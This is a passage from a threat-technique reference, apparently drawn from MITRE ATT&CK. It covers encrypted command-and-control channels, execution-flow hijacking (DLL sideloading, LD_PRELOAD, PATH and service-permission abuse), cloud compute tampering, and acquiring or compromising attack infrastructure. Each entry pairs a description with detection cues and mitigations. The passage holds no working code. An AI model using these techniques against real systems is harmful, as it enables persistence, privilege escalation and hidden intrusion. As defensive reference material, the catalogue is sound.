Adversaries may employ a known symmetric encryption algorithm to conceal command and control traffic rather than relying on any inherent protections provided by a communication protocol. Symmetric encryption algorithms use the same key for plaintext encryption and ciphertext decryption. Common symmetric encryption algorithms include AES, DES, 3DES, Blowfish, and RC4.
Detect: Unexpected processes (e.g., bash, python, custom binaries) dynamically loading libcrypto or performing AES/RC4 encryption operations, then initiating outbound sessions with abnormal byte entropy or asymmetric traffic patterns.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1573/001

## T1573.002: Encrypted Channel: Asymmetric Cryptography
names: t1573.002; asymmetric cryptography
Tactic: command and control
Adversaries may employ a known asymmetric encryption algorithm to conceal command and control traffic rather than relying on any inherent protections provided by a communication protocol. Asymmetric cryptography, also known as public key cryptography, uses a keypair per party: one public that can be freely distributed, and one private. Due to how the keys are generated, the sender encrypts data with the receiver’s public key and the receiver decrypts the data with their private key. This ensures that only the intended recipient can read the encrypted data. Common public key encryption algorithms include RSA and ElGamal.
For efficiency, many protocols (including SSL/TLS) use symmetric cryptography once a connection is established, but use asymmetric cryptography to establish or transmit a key. As such, these protocols are classified as Asymmetric Cryptography.
Detect: Processes (e.g., bash, python, custom binaries) dynamically linking libcrypto/libssl for RSA key exchange, then creating external connections with abnormal certificate validation or handshake anomalies.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
- SSL/TLS Inspection: SSL/TLS inspection can be used to see the contents of encrypted sessions to look for network-based indicators of malware communication protocols.
Read more: https://attack.mitre.org/techniques/T1573/002

## T1574: Hijack Execution Flow
names: t1574; hijack execution flow
Tactic: stealth, execution
Adversaries may execute their own malicious payloads by hijacking the way operating systems run programs. Hijacking execution flow can be for the purposes of persistence, since this hijacked execution may reoccur over time. Adversaries may also use these mechanisms to elevate privileges or evade defenses, such as application control or other restrictions on execution.
There are many ways an adversary may hijack the flow of execution, including by manipulating how the operating system locates programs to be executed. How the operating system locates libraries to be used by a program can also be intercepted. Locations where the operating system looks for programs/resources, such as file directories and in the case of Windows the Registry, could also be poisoned to include malicious payloads.
Detect: Adversary manipulation of shared library paths, environment variables, or replacement of service binaries.
Prevent:
- User Account Control: Turn off UAC's privilege elevation for standard users HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System to automatically deny elevation requests, add: "ConsentPromptBehaviorUser"=dword:00000000.
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of behaviors related to process injection/memory tampering based on common sequences of indicators (ex: execution of specific API functions).
- Restrict Library Loading: Disallow loading of remote DLLs.
- Audit: Use auditing tools capable of detecting hijacking opportunities on systems within an enterprise and correct them.
Read more: https://attack.mitre.org/techniques/T1574

## T1574.001: Hijack Execution Flow: DLL
names: t1574.001
Tactic: stealth, execution
Adversaries may abuse dynamic-link library files (DLLs) in order to achieve persistence, escalate privileges, and evade defenses. DLLs are libraries that contain code and data that can be simultaneously utilized by multiple programs. While DLLs are not malicious by nature, they can be abused through mechanisms such as side-loading, hijacking search order, and phantom DLL hijacking.
Specific ways DLLs are abused by adversaries include:
### DLL Sideloading
Adversaries may execute their own malicious payloads by side-loading DLLs. Side-loading involves hijacking which DLL a program loads by planting and then invoking a legitimate application that executes their payload(s).
Detect: DLL hijacking behaviors including unexpected DLL loads from non-standard directories, replacement of DLLs, phantom DLL insertion, redirection file creation, and substitution of legitimate DLLs.
Prevent:
- Execution Prevention: Identify and block potentially malicious software executed through DLL hijacking by using application control solutions capable of blocking DLLs loaded by legitimate software.
- Restrict Library Loading: Disallow loading of remote DLLs.
- Update Software: Update software regularly to include patches that fix DLL side-loading vulnerabilities.
- Audit: Use auditing tools capable of detecting DLL search order hijacking opportunities on systems within an enterprise and correct them.
Read more: https://attack.mitre.org/techniques/T1574/001

## T1574.004: Hijack Execution Flow: Dylib Hijacking
names: t1574.004; dylib hijacking
Tactic: stealth, execution
Adversaries may execute their own payloads by placing a malicious dynamic library (dylib) with an expected name in a path a victim application searches at runtime. The dynamic loader will try to find the dylibs based on the sequential order of the search paths. Paths to dylibs may be prefixed with @rpath, which allows developers to use relative paths to specify an array of search paths used at runtime based on the location of the executable. Additionally, if weak linking is used, such as the LC_LOAD_WEAK_DYLIB function, an application will still execute even if an expected dylib is not present. Weak linking enables developers to run an application on multiple macOS versions as new APIs are added.
Detect: Detection focuses on adversaries placing or modifying malicious dylibs in locations searched by legitimate applications.
Prevent:
- Restrict File and Directory Permissions: Set directory access controls to prevent file writes to the search paths for applications, both in the folders where applications are run from and the standard dylib folders.
Read more: https://attack.mitre.org/techniques/T1574/004

## T1574.005: Hijack Execution Flow: Executable Installer File Permissions Weakness
names: t1574.005; executable installer file permissions weakness
Tactic: stealth, execution
Adversaries may execute their own malicious payloads by hijacking the binaries used by an installer. These processes may automatically execute specific binaries as part of their functionality or to perform other actions. If the permissions on the file system directory containing a target binary, or permissions on the binary itself, are improperly set, then the target binary may be overwritten with another binary using user-level permissions and executed by the original process. If the original process and thread are running under a higher permissions level, then the replaced binary will also execute under higher-level permissions, which could include SYSTEM.
Detect: Executables written or modified in installer directories (e.g., %TEMP% subdirectories or Program Files installer paths) followed by execution under elevated context.
Prevent:
- Audit: Use auditing tools capable of detecting file system permissions abuse opportunities on systems within an enterprise and correct them.
- User Account Control: Turn off UAC's privilege elevation for standard users HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System to automatically deny elevation requests, add: "ConsentPromptBehaviorUser"=dword:00000000.
- User Account Management: Limit privileges of user accounts and groups so that only authorized administrators can interact with service changes and service binary target path locations.
Read more: https://attack.mitre.org/techniques/T1574/005

## T1574.006: Hijack Execution Flow: Dynamic Linker Hijacking
names: t1574.006; dynamic linker hijacking
Tactic: stealth, execution
Adversaries may execute their own malicious payloads by hijacking environment variables the dynamic linker uses to load shared libraries. During the execution preparation phase of a program, the dynamic linker loads specified absolute paths of shared libraries from various environment variables and files, such as LD_PRELOAD on Linux or DYLD_INSERT_LIBRARIES on macOS. Libraries specified in environment variables are loaded first, taking precedence over system libraries with the same function name. Each platform's linker uses an extensive list of environment variables at different points in execution. These variables are often used by developers to debug binaries without needing to recompile, deconflict mapped symbols, and implement custom functions in the original library.
Detect: Detection focuses on identifying abuse of LD_PRELOAD and related linker variables.
Prevent:
- Operating System Configuration: When System Integrity Protection (SIP) is enabled in macOS, the aforementioned environment variables are ignored when executing protected binaries.
- Execution Prevention: Adversaries may use new payloads to execute this technique.
Read more: https://attack.mitre.org/techniques/T1574/006

## T1574.007: Hijack Execution Flow: Path Interception by PATH Environment Variable
names: t1574.007; path interception by path environment variable
Tactic: stealth, execution
Adversaries may execute their own malicious payloads by hijacking environment variables used to load libraries. The PATH environment variable contains a list of directories (User and System) that the OS searches sequentially through in search of the binary that was called from a script or the command line.
Adversaries can place a malicious program in an earlier entry in the list of directories stored in the PATH environment variable, resulting in the operating system executing the malicious binary rather than the legitimate binary when it searches sequentially through that PATH listing.
Detect: User modification of the $PATH environment variable in shell configuration files or direct runtime PATH changes, followed by execution of binaries from user-controlled directories.
Prevent:
- Restrict File and Directory Permissions: Ensure that proper permissions and directory access control are set to deny users the ability to write files to the top-level directory C: and system directories, such as C:\Windows\, to reduce places where malicious files could be placed for execution.
- Execution Prevention: Adversaries will likely need to place new binaries in locations to be executed through this weakness.
- Audit: Find and eliminate path interception weaknesses in program configuration files, scripts, the PATH environment variable, services, and in shortcuts by surrounding PATH variables with quotation marks when functions allow for them.
Read more: https://attack.mitre.org/techniques/T1574/007

## T1574.008: Hijack Execution Flow: Path Interception by Search Order Hijacking
names: t1574.008; path interception by search order hijacking
Tactic: stealth, execution
Adversaries may execute their own malicious payloads by hijacking the search order used to load other programs. Because some programs do not call other programs using the full path, adversaries may place their own file in the directory where the calling program is located, causing the operating system to launch their malicious software at the request of the calling program.
Detect: Processes executing binaries named after legitimate system utilities (e.g., net.exe, findstr.exe, python.exe) from non-standard or application-specific directories, combined with file creation or modification events for such binaries.
Prevent:
- Execution Prevention: Adversaries will likely need to place new binaries in locations to be executed through this weakness.
- Restrict File and Directory Permissions: Ensure that proper permissions and directory access control are set to deny users the ability to write files to the top-level directory C: and system directories, such as C:\Windows\, to reduce places where malicious files could be placed for execution.
- Audit: Find and eliminate path interception weaknesses in program configuration files, scripts, the PATH environment variable, services, and in shortcuts by surrounding PATH variables with quotation marks when functions allow for them.
Read more: https://attack.mitre.org/techniques/T1574/008

## T1574.009: Hijack Execution Flow: Path Interception by Unquoted Path
names: t1574.009; path interception by unquoted path
Tactic: stealth, execution
Adversaries may execute their own malicious payloads by hijacking vulnerable file path references. Adversaries can take advantage of paths that lack surrounding quotations by placing an executable in a higher level directory within the path, so that Windows will choose the adversary's executable to launch.
Detect: Unquoted service or shortcut paths that contain spaces and allow path interception by higher-level executables.
Prevent:
- Audit: Find and eliminate path interception weaknesses in program configuration files, scripts, the PATH environment variable, services, and in shortcuts by surrounding PATH variables with quotation marks when functions allow for them.
- Execution Prevention: Adversaries will likely need to place new binaries in locations to be executed through this weakness.
- Restrict File and Directory Permissions: Ensure that proper permissions and directory access control are set to deny users the ability to write files to the top-level directory C: and system directories, such as C:\Windows\, to reduce places where malicious files could be placed for execution.
Read more: https://attack.mitre.org/techniques/T1574/009

## T1574.010: Hijack Execution Flow: Services File Permissions Weakness
names: t1574.010; services file permissions weakness
Tactic: stealth, execution
Adversaries may execute their own malicious payloads by hijacking the binaries used by services. Adversaries may use flaws in the permissions of Windows services to replace the binary that is executed upon service start. These service processes may automatically execute specific binaries as part of their functionality or to perform other actions. If the permissions on the file system directory containing a target binary, or permissions on the binary itself are improperly set, then the target binary may be overwritten with another binary using user-level permissions and executed by the original process. If the original process and thread are running under a higher permissions level, then the replaced binary will also execute under higher-level permissions, which could include SYSTEM.
Detect: Modification or replacement of service executables due to weak file or directory permissions.
Prevent:
- User Account Management: Limit privileges of user accounts and groups so that only authorized administrators can interact with service changes and service binary target path locations.
- Audit: Use auditing tools capable of detecting file system permissions abuse opportunities on systems within an enterprise and correct them.
- User Account Control: Turn off UAC's privilege elevation for standard users HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Systemto automatically deny elevation requests, add: "ConsentPromptBehaviorUser"=dword:00000000.
Read more: https://attack.mitre.org/techniques/T1574/010

## T1574.011: Hijack Execution Flow: Services Registry Permissions Weakness
names: t1574.011; services registry permissions weakness
Tactic: stealth, execution
Adversaries may execute their own malicious payloads by hijacking the Registry entries used by services. Flaws in the permissions for Registry keys related to services can allow adversaries to redirect the originally specified executable to one they control, launching their own code when a service starts. Windows stores local service configuration information in the Registry under HKLM\SYSTEM\CurrentControlSet\Services. The information stored under a service's Registry keys can be manipulated to modify a service's execution parameters through tools such as the service controller, sc.exe, PowerShell, or Reg. Access to Registry keys is controlled through access control lists and user permissions.
Detect: Unauthorized modification of service-related registry keys such as ImagePath, FailureCommand, ServiceDll, or Performance/Parameters keys.
Prevent:
- Restrict Registry Permissions: Ensure proper permissions are set for Registry hives to prevent users from modifying keys for system components that may lead to privilege escalation.
Read more: https://attack.mitre.org/techniques/T1574/011

## T1574.012: Hijack Execution Flow: COR_PROFILER
names: t1574.012
Tactic: stealth, execution
Adversaries may leverage the COR_PROFILER environment variable to hijack the execution flow of programs that load the .NET CLR. The COR_PROFILER is a .NET Framework feature which allows developers to specify an unmanaged (or external of .NET) profiling DLL to be loaded into each .NET process that loads the Common Language Runtime (CLR). These profilers are designed to monitor, troubleshoot, and debug managed code executed by the .NET CLR.
Detect: Modification of COR_PROFILER-related environment variables or Registry keys (COR_ENABLE_PROFILING, COR_PROFILER, COR_PROFILER_PATH), combined with anomalous .NET process creation or unmanaged DLL loads.
Prevent:
- Restrict Registry Permissions: Ensure proper permissions are set for Registry hives to prevent users from modifying keys associated with COR_PROFILER.
- Execution Prevention: Identify and block potentially malicious unmanaged COR_PROFILER profiling DLLs by using application control solutions like AppLocker that are capable of auditing and/or blocking unapproved DLLs.
- User Account Management: Limit the privileges of user accounts so that only authorized administrators can edit system environment variables.
Read more: https://attack.mitre.org/techniques/T1574/012

## T1574.013: Hijack Execution Flow: KernelCallbackTable
names: t1574.013
Tactic: stealth, execution
Adversaries may abuse the KernelCallbackTable of a process to hijack its execution flow in order to run their own payloads. The KernelCallbackTable can be found in the Process Environment Block (PEB) and is initialized to an array of graphic functions available to a GUI process once user32.dll is loaded.
An adversary may hijack the execution flow of a process using the KernelCallbackTable by replacing an original callback function with a malicious payload. Modifying callback functions can be achieved in various ways involving related behaviors such as Reflective Code Loading or Process Injection into another process.
Detect: Unexpected modification of the KernelCallbackTable in a process’s PEB followed by invocation of modified callback functions (e.g., fnCOPYDATA) through Windows messages.
Prevent:
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of behaviors related to process injection/memory tampering based on common sequences of indicators (ex: execution of specific API functions).
Read more: https://attack.mitre.org/techniques/T1574/013

## T1574.014: Hijack Execution Flow: AppDomainManager
names: t1574.014
Tactic: stealth, execution
Adversaries may execute their own malicious payloads by hijacking how the .NET AppDomainManager loads assemblies. The .NET framework uses the AppDomainManager class to create and manage one or more isolated runtime environments (called application domains) inside a process to host the execution of .NET applications. Assemblies (.exe or .dll binaries compiled to run as .NET code) may be loaded into an application domain as executable code.
Detect: Detection focuses on unauthorized manipulation of .NET AppDomainManager behavior.
Prevent:
- Restrict File and Directory Permissions: Install .NET applications and related software in write-protected locations.
Read more: https://attack.mitre.org/techniques/T1574/014

## T1578: Modify Cloud Compute Infrastructure
names: t1578; modify cloud compute infrastructure
Tactic: defense impairment
An adversary may attempt to modify a cloud account's compute service infrastructure to evade defenses. A modification to the compute service infrastructure can include the creation, deletion, or modification of one or more components such as compute instances, virtual machines, and snapshots.
Permissions gained from the modification of infrastructure components may bypass restrictions that prevent access to existing infrastructure. Modifying infrastructure components may also allow an adversary to evade detection and remove evidence of their presence.
Detect: Detection focuses on identifying unauthorized or anomalous changes to compute infrastructure components.
Prevent:
- User Account Management: Limit permissions for creating, deleting, and otherwise altering compute components in accordance with least privilege.
- Audit: Routinely monitor user permissions to ensure only the expected users have the capability to modify cloud compute infrastructure components.
Read more: https://attack.mitre.org/techniques/T1578

## T1578.001: Modify Cloud Compute Infrastructure: Create Snapshot
names: t1578.001; create snapshot
Tactic: defense impairment
An adversary may create a snapshot or data backup within a cloud account to evade defenses. A snapshot is a point-in-time copy of an existing cloud compute component such as a virtual machine (VM), virtual hard drive, or volume. An adversary may leverage permissions to create a snapshot in order to bypass restrictions that prevent access to existing compute service infrastructure, unlike in Revert Cloud Instance where an adversary may revert to a snapshot to evade detection and remove evidence of their presence.
An adversary may Create Cloud Instance, mount one or more created snapshots to that instance, and then apply a policy that allows the adversary access to the created instance, such as a firewall policy that allows them inbound and outbound SSH access.
Detect: Detection focuses on correlating snapshot creation events with subsequent instance creation and mounting activities.
Prevent:
- Audit: Routinely check user permissions to ensure only the expected users have the capability to create snapshots and backups.
- User Account Management: Limit permissions for creating snapshots or backups in accordance with least privilege.
Read more: https://attack.mitre.org/techniques/T1578/001

## T1578.002: Modify Cloud Compute Infrastructure: Create Cloud Instance
names: t1578.002; create cloud instance
Tactic: defense impairment
An adversary may create a new instance or virtual machine (VM) within the compute service of a cloud account to evade defenses. Creating a new instance may allow an adversary to bypass firewall rules and permissions that exist on instances currently residing within an account. An adversary may Create Snapshot of one or more volumes in an account, create a new instance, mount the snapshots, and then apply a less restrictive security policy to collect Data from Local System or for Remote Data Staging.
Creating a new instance may also allow an adversary to carry out malicious activity within an environment without affecting the execution of current running instances.
Detect: Detection focuses on abnormal or unauthorized cloud instance creation events.
Prevent:
- Audit: Routinely check user permissions to ensure only the expected users have the capability to create new instances.
- User Account Management: Limit permissions for creating new instances in accordance with least privilege.
Read more: https://attack.mitre.org/techniques/T1578/002

## T1578.003: Modify Cloud Compute Infrastructure: Delete Cloud Instance
names: t1578.003; delete cloud instance
Tactic: defense impairment
An adversary may delete a cloud instance after they have performed malicious activities in an attempt to evade detection and remove evidence of their presence. Deleting an instance or virtual machine can remove valuable forensic artifacts and other evidence of suspicious behavior if the instance is not recoverable.
An adversary may also Create Cloud Instance and later terminate the instance after achieving their objectives.
Detect: Defenders can detect suspicious cloud instance deletions by correlating events across authentication, instance lifecycle, and account activity.
Prevent:
- User Account Management: Limit permissions for deleting new instances in accordance with least privilege.
- Audit: Routinely check user permissions to ensure only the expected users have the capability to delete new instances.
Read more: https://attack.mitre.org/techniques/T1578/003

## T1578.004: Modify Cloud Compute Infrastructure: Revert Cloud Instance
names: t1578.004; revert cloud instance
Tactic: defense impairment
An adversary may revert changes made to a cloud instance after they have performed malicious activities in attempt to evade detection and remove evidence of their presence. In highly virtualized environments, such as cloud-based infrastructure, this may be accomplished by restoring virtual machine (VM) or data storage snapshots through the cloud management dashboard or cloud APIs.
Another variation of this technique is to utilize temporary storage attached to the compute instance. Most cloud providers provide various types of storage including persistent, local, and/or ephemeral, with the ephemeral types often reset upon stop/restart of the VM.
Detect: Defenders can detect suspicious reversion of cloud compute instances by monitoring for unusual snapshot restores, rollback actions, or ephemeral storage resets that occur outside expected administrative workflows.
Read more: https://attack.mitre.org/techniques/T1578/004

## T1578.005: Modify Cloud Compute Infrastructure: Modify Cloud Compute Configurations
names: t1578.005; modify cloud compute configurations
Tactic: defense impairment
Adversaries may modify settings that directly affect the size, locations, and resources available to cloud compute infrastructure in order to evade defenses. These settings may include service quotas, subscription associations, tenant-wide policies, or other configurations that impact available compute. Such modifications may allow adversaries to abuse the victim’s compute resources to achieve their goals, potentially without affecting the execution of running instances and/or revealing their activities to the victim.
Detect: Defenders should monitor for anomalous or unauthorized changes to cloud compute configurations that alter quotas, tenant-wide policies, subscription associations, or allowed deployment regions.
Prevent:
- User Account Management: Limit permissions to request quotas adjustments or modify tenant-level compute setting to only those required.
- Audit: Routinely monitor user permissions to ensure only the expected users have the capability to request quota adjustments or modify tenant-level compute settings.
Read more: https://attack.mitre.org/techniques/T1578/005

## T1580: Cloud Infrastructure Discovery
names: t1580; cloud infrastructure discovery
Tactic: discovery
An adversary may attempt to discover infrastructure and resources that are available within an infrastructure-as-a-service (IaaS) environment. This includes compute service resources such as instances, virtual machines, and snapshots as well as resources of other services including the storage and database services.
Detect: Defenders should monitor for suspicious enumeration of cloud infrastructure components via APIs or CLI tools.
Prevent:
- User Account Management: Limit permissions to discover cloud infrastructure in accordance with least privilege.
Read more: https://attack.mitre.org/techniques/T1580

## T1583: Acquire Infrastructure
names: t1583
Tactic: resource development
Adversaries may buy, lease, rent, or obtain infrastructure that can be used during targeting. A wide variety of infrastructure exists for hosting and orchestrating adversary operations. Infrastructure solutions include physical or cloud servers, domains, and third-party web services. Some infrastructure providers offer free trial periods, enabling infrastructure acquisition at limited to no cost. Additionally, botnets are available for rent or purchase.
Detect: Monitor for contextual data about an Internet-facing resource gathered from a scan, such as running services or ports that may buy, lease, or rent infrastructure that can be used during targeting.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1583

## T1583.001: Acquire Infrastructure: Domains
names: t1583.001
Tactic: resource development
Adversaries may acquire domains that can be used during targeting. Domain names are the human readable names used to represent one or more IP addresses. They can be purchased or, in some cases, acquired for free.
Adversaries may use acquired domains for a variety of purposes, including for Phishing, Drive-by Compromise, and Command and Control. Adversaries may choose domains that are similar to legitimate domains, including through use of homoglyphs or use of a different top-level domain (TLD). Typosquatting may be used to aid in delivery of payloads via Drive-by Compromise. Adversaries may also use internationalized domain names (IDNs) and different character sets (e.g. Cyrillic, Greek, etc.) to execute "IDN homograph attacks," creating visually similar lookalike domains used to deliver malware to victim machines.
Detect: Monitor logged domain name system (DNS) data for purchased domains that can be used during targeting.
Prevent:
- Pre-compromise: Organizations may intentionally register similar domains to their own to deter adversaries from creating typosquatting domains.
Read more: https://attack.mitre.org/techniques/T1583/001

## T1583.002: Acquire Infrastructure: DNS Server
names: t1583.002
Tactic: resource development
Adversaries may set up their own Domain Name System (DNS) servers that can be used during targeting. During post-compromise activity, adversaries may utilize DNS traffic for various tasks, including for Command and Control (ex: Application Layer Protocol). Instead of hijacking existing DNS servers, adversaries may opt to configure and run their own DNS servers in support of operations.
By running their own DNS servers, adversaries can have more control over how they administer server-side DNS C2 traffic (DNS). With control over a DNS server, adversaries can configure DNS applications to provide conditional responses to malware and, generally, have more flexibility in the structure of the DNS-based C2 channel.
Detect: Much of this activity will take place outside the visibility of the target organization, making detection of this behavior difficult.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1583/002

## T1583.003: Acquire Infrastructure: Virtual Private Server
names: t1583.003
Tactic: resource development
Adversaries may rent Virtual Private Servers (VPSs) that can be used during targeting. There exist a variety of cloud service providers that will sell virtual machines/containers as a service. By utilizing a VPS, adversaries can make it difficult to physically tie back operations to them. The use of cloud infrastructure can also make it easier for adversaries to rapidly provision, modify, and shut down their infrastructure.
Acquiring a VPS for use in later stages of the adversary lifecycle, such as Command and Control, can allow adversaries to benefit from the ubiquity and trust associated with higher reputation cloud service providers. Adversaries may also acquire infrastructure from VPS service providers that are known for renting VPSs with minimal registration information, allowing for more anonymous acquisitions of infrastructure.
Detect: Once adversaries have provisioned a VPS (ex: for use as a command and control server), internet scans may reveal servers that adversaries have acquired.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1583/003

## T1583.004: Acquire Infrastructure: Server
names: t1583.004
Tactic: resource development
Adversaries may buy, lease, rent, or obtain physical servers that can be used during targeting. Use of servers allows an adversary to stage, launch, and execute an operation. During post-compromise activity, adversaries may utilize servers for various tasks, such as watering hole operations in Drive-by Compromise, enabling Phishing operations, or facilitating Command and Control. Instead of compromising a third-party Server or renting a Virtual Private Server, adversaries may opt to configure and run their own servers in support of operations. Free trial periods of cloud servers may also be abused.
Adversaries may only need a lightweight setup if most of their activities will take place using online infrastructure. Or, they may need to build extensive infrastructure if they want to test, communicate, and control other aspects of their activities on their own systems.
Detect: Much of this activity will take place outside the visibility of the target organization, making detection of this behavior difficult.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1583/004

## T1583.005: Acquire Infrastructure: Botnet
names: t1583.005
Tactic: resource development
Adversaries may buy, lease, or rent a network of compromised systems that can be used during targeting. A botnet is a network of compromised systems that can be instructed to perform coordinated tasks. Adversaries may purchase a subscription to use an existing botnet from a booter/stresser service.
Internet-facing edge devices and related network appliances that are end-of-life (EOL) and unsupported by their manufacturers are commonly acquired for botnet activities. Adversaries may lease operational relay box (ORB) networks – consisting of virtual private servers (VPS), small office/home office (SOHO) routers, or Internet of Things (IoT) devices – to serve as a botnet.
Detect: Much of this activity will take place outside the visibility of the target organization, making detection of this behavior difficult.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1583/005

## T1583.006: Acquire Infrastructure: Web Services
names: t1583.006
Tactic: resource development
Adversaries may register for web services that can be used during targeting. A variety of popular websites exist for adversaries to register for a web-based service that can be abused during later stages of the adversary lifecycle, such as during Command and Control (Web Service), Exfiltration Over Web Service, or Phishing. Using common services, such as those offered by Google, GitHub, or Twitter, makes it easier for adversaries to hide in expected noise. By utilizing a web service, adversaries can make it difficult to physically tie back operations to them.
Detect: Once adversaries leverage the web service as infrastructure (ex: for command and control), it may be possible to look for unique characteristics associated with adversary software, if known.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1583/006

## T1583.007: Acquire Infrastructure: Serverless
names: t1583.007
Tactic: resource development
Adversaries may purchase and configure serverless cloud infrastructure, such as Cloudflare Workers, AWS Lambda functions, or Google Apps Scripts, that can be used during targeting. By utilizing serverless infrastructure, adversaries can make it more difficult to attribute infrastructure used during operations back to them.
Once acquired, the serverless runtime environment can be leveraged to either respond directly to infected machines or to Proxy traffic to an adversary-owned command and control server. As traffic generated by these functions will appear to come from subdomains of common cloud providers, it may be difficult to distinguish from ordinary traffic to these providers - making it easier to Hide Infrastructure.
Detect: Once adversaries leverage serverless functions as infrastructure (ex: for command and control), it may be possible to look for unique characteristics associated with adversary software, if known.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1583/007

## T1583.008: Acquire Infrastructure: Malvertising
names: t1583.008
Tactic: resource development
Adversaries may purchase online advertisements that can be abused to distribute malware to victims. Ads can be purchased to plant as well as favorably position artifacts in specific locations online, such as prominently placed within search engine results. These ads may make it more difficult for users to distinguish between actual search results and advertisements. Purchased ads may also target specific audiences using the advertising network’s capabilities, potentially further taking advantage of the trust inherently given to search engines and popular websites.
Detect: If infrastructure or patterns in the malicious web content related to malvertising have been previously identified, internet scanning may uncover when an adversary has staged malicious web content.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1583/008

## T1584: Compromise Infrastructure
names: t1584
Tactic: resource development
Adversaries may compromise third-party infrastructure that can be used during targeting. Infrastructure solutions include physical or cloud servers, domains, network devices, and third-party web and DNS services. Instead of buying, leasing, or renting infrastructure an adversary may compromise infrastructure and use it during other phases of the adversary lifecycle. Additionally, adversaries may compromise numerous machines to form a botnet they can leverage.
Detect: Once adversaries have provisioned compromised infrastructure (ex: a server for use in command and control), internet scans may help proactively discover compromised infrastructure.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1584

## T1584.001: Compromise Infrastructure: Domains
names: t1584.001
Tactic: resource development
Adversaries may hijack domains and/or subdomains that can be used during targeting. Domain registration hijacking is the act of changing the registration of a domain name without the permission of the original registrant. Adversaries may gain access to an email account for the person listed as the owner of the domain. The adversary can then claim that they forgot their password in order to make changes to the domain registration. Other possibilities include social engineering a domain registration help desk to gain access to an account, taking advantage of renewal process gaps, or compromising a cloud service that enables managing domains (e.g., AWS Route53).
Detect: Monitor for logged domain name system (DNS) registry data that may hijack domains and/or subdomains that can be used during targeting.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1584/001

## T1584.002: Compromise Infrastructure: DNS Server
names: t1584.002
Tactic: resource development
Adversaries may compromise third-party DNS servers that can be used during targeting. During post-compromise activity, adversaries may utilize DNS traffic for various tasks, including for Command and Control (ex: Application Layer Protocol). Instead of setting up their own DNS servers, adversaries may compromise third-party DNS servers in support of operations.
Detect: Monitor for queried domain name system (DNS) registry data that may compromise third-party DNS servers that can be used during targeting.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1584/002

## T1584.003: Compromise Infrastructure: Virtual Private Server
names: t1584.003
Tactic: resource development
Adversaries may compromise third-party Virtual Private Servers (VPSs) that can be used during targeting. There exist a variety of cloud service providers that will sell virtual machines/containers as a service. Adversaries may compromise VPSs purchased by third-party entities. By compromising a VPS to use as infrastructure, adversaries can make it difficult to physically tie back operations to themselves.
Compromising a VPS for use in later stages of the adversary lifecycle, such as Command and Control, can allow adversaries to benefit from the ubiquity and trust associated with higher reputation cloud service providers as well as that added by the compromised third-party.
Detect: Once adversaries have provisioned software on a compromised VPS (ex: for use as a command and control server), internet scans may reveal VPSs that adversaries have compromised.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1584/003

## T1584.004: Compromise Infrastructure: Server
names: t1584.004
Tactic: resource development
Adversaries may compromise third-party servers that can be used during targeting. Use of servers allows an adversary to stage, launch, and execute an operation. During post-compromise activity, adversaries may utilize servers for various tasks, including for Command and Control. Instead of purchasing a Server or Virtual Private Server, adversaries may compromise third-party servers in support of operations.
Adversaries may also compromise web servers to support watering hole operations, as in Drive-by Compromise, or email servers to support Phishing operations.
Detect: Once adversaries have provisioned software on a compromised server (ex: for use as a command and control server), internet scans may reveal servers that adversaries have compromised.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1584/004

## T1584.005: Compromise Infrastructure: Botnet
names: t1584.005
Tactic: resource development
Adversaries may compromise numerous third-party systems to form a botnet that can be used during targeting. A botnet is a network of compromised systems that can be instructed to perform coordinated tasks. Instead of purchasing/renting a botnet from a booter/stresser service, adversaries may build their own botnet by compromising numerous third-party systems. Adversaries may also conduct a takeover of an existing botnet, such as redirecting bots to adversary-controlled C2 servers. With a botnet at their disposal, adversaries may perform follow-on activity such as large-scale Phishing or Distributed Denial of Service (DDoS).
Detect: Much of this activity will take place outside the visibility of the target organization, making detection of this behavior difficult.
Prevent:
